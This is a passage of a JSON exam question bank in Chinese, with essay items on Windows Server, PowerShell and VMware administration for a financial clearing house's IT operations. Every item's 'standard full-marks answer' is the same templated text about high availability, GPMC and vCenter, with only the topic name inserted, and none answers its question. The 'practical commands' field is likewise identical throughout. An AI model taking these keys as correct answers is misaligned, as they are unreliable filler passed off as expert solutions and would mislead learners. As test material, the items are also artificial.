      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【GPO 備份管理 (GPMC 原生備份與 AGPM)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：GPO 備份管理 (GPMC 原生備份與 AGPM)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 331,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 自動化 (物件導向管線優勢)",
      "stem": "深入剖析 PowerShell 物件導向管線 (Object Pipeline `|`) 相較於傳統 Linux Bash 純文字串流的革命性優勢：傳遞強型別 .NET 物件、直覺呼叫屬性與方法、避免脆弱的文字切割 (awk/sed)，並舉例說明管線物件流動實例。",
      "keyPoints": [
        "關鍵考點一：針對【PowerShell 自動化 (物件導向管線優勢)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 PowerShell 自動化 (物件導向管線優勢) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【PowerShell 自動化 (物件導向管線優勢)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：PowerShell 自動化 (物件導向管線優勢)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 332,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 帳號治理 (Get-ADUser 實戰)",
      "stem": "編寫一段標準 PowerShell 腳本：批次查詢全公司所有超過 90 天未登入 (LastLogonDate) 且處於啟用狀態的網域帳號，自動將其帳號設定為停用 (Disable-ADAccount)、添加管理備註，並將受影響帳號清單匯出為 CSV 報表供資安稽核存查。",
      "keyPoints": [
        "關鍵考點一：針對【PowerShell 帳號治理 (Get-ADUser 實戰)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 PowerShell 帳號治理 (Get-ADUser 實戰) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【PowerShell 帳號治理 (Get-ADUser 實戰)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：PowerShell 帳號治理 (Get-ADUser 實戰)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 333,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 執行原則 (ExecutionPolicy 剖析)",
      "stem": "深入分析 PowerShell 執行原則（Restricted, RemoteSigned, AllSigned, Bypass）之技術本質：為何微軟官方明確定義其為「防誤觸的安全防護網而非安全邊界 (Security Boundary)」、列舉攻擊者常見之繞過手段，並提出真正的防護加固解法。",
      "keyPoints": [
        "關鍵考點一：針對【PowerShell 執行原則 (ExecutionPolicy 剖析)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 PowerShell 執行原則 (ExecutionPolicy 剖析) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【PowerShell 執行原則 (ExecutionPolicy 剖析)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：PowerShell 執行原則 (ExecutionPolicy 剖析)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 334,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 語言加固 (受限語言模式 CLM)",
      "stem": "受限語言模式 (Constrained Language Mode, CLM) 是抵禦無檔案攻擊的核心防線。請說明 CLM 如何嚴格封鎖調用任意 .NET API、禁止反射載入記憶體 (Reflection) 與 Add-Type 自訂代碼，以及如何透過系統環境變數或 WDAC 原則強制全域啟用 CLM。",
      "keyPoints": [
        "關鍵考點一：針對【PowerShell 語言加固 (受限語言模式 CLM)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 PowerShell 語言加固 (受限語言模式 CLM) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【PowerShell 語言加固 (受限語言模式 CLM)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：PowerShell 語言加固 (受限語言模式 CLM)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 335,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 遠端管理 (Enter-PSSession vs Invoke-Command)",
      "stem": "比較 PowerShell 遠端管理 (WinRM) 的兩大命令：`Enter-PSSession` (1:1 互動式維運) 與 `Invoke-Command` (1:N 平行派送)。撰寫一段使用 `Invoke-Command` 同時向 50 台伺服器平行派送查詢 OS 補丁等級與磁碟可用空間的維運腳本。",
      "keyPoints": [
        "關鍵考點一：針對【PowerShell 遠端管理 (Enter-PSSession vs Invoke-Command)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 PowerShell 遠端管理 (Enter-PSSession vs Invoke-Command) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【PowerShell 遠端管理 (Enter-PSSession vs Invoke-Command)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：PowerShell 遠端管理 (Enter-PSSession vs Invoke-Command)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 336,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 日誌查詢 (Get-WinEvent FilterHashtable)",
      "stem": "對比 `Get-EventLog` 與 `Get-WinEvent`，說明為何 `Get-WinEvent -FilterHashtable` 能在伺服器端達到百倍查詢效能。撰寫一段過濾安全性日誌中最近 24 小時 Event ID 4625（登入失敗）且按失敗次數排名的鑑識腳本。",
      "keyPoints": [
        "關鍵考點一：針對【PowerShell 日誌查詢 (Get-WinEvent FilterHashtable)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 PowerShell 日誌查詢 (Get-WinEvent FilterHashtable) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【PowerShell 日誌查詢 (Get-WinEvent FilterHashtable)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：PowerShell 日誌查詢 (Get-WinEvent FilterHashtable)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 337,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 最小特權委派 (JEA 架構實施)",
      "stem": "說明微軟 Just Enough Administration (JEA) 的運作架構：如何透過工作階段設定檔 (.pssc) 與角色能力檔 (.psrc)，限制一線操作員僅能執行特定的重開機或服務重啟指令，且底層以高特權虛擬帳戶代理執行以消除管理員權限。",
      "keyPoints": [
        "關鍵考點一：針對【PowerShell 最小特權委派 (JEA 架構實施)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 PowerShell 最小特權委派 (JEA 架構實施) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【PowerShell 最小特權委派 (JEA 架構實施)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：PowerShell 最小特權委派 (JEA 架構實施)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 338,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 性能優化 (Measure-Command 剖析)",
      "stem": "說明 `Measure-Command` 在 PowerShell 腳本效能調校中之應用，並比較使用 `Where-Object` (管線逐筆過濾) 與直接使用 Cmdlet 內建之 `-Filter` 參數在查詢 10,000 筆 Active Directory 物件時所產生的巨大耗時差距。",
      "keyPoints": [
        "關鍵考點一：針對【PowerShell 性能優化 (Measure-Command 剖析)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 PowerShell 性能優化 (Measure-Command 剖析) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【PowerShell 性能優化 (Measure-Command 剖析)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：PowerShell 性能優化 (Measure-Command 剖析)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 339,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 網路診斷 (Test-NetConnection 實戰)",
      "stem": "在受限的金融伺服器上禁止安裝第三方 Telnet/PuTTY 工具時，說明如何利用原生 `Test-NetConnection (tnc)` 指令檢測目標伺服器特定通訊埠連通性 (如 TCP 445, 3389, 5985)、路由追蹤與 DNS 解析，並輸出結構化結果。",
      "keyPoints": [
        "關鍵考點一：針對【PowerShell 網路診斷 (Test-NetConnection 實戰)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 PowerShell 網路診斷 (Test-NetConnection 實戰) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
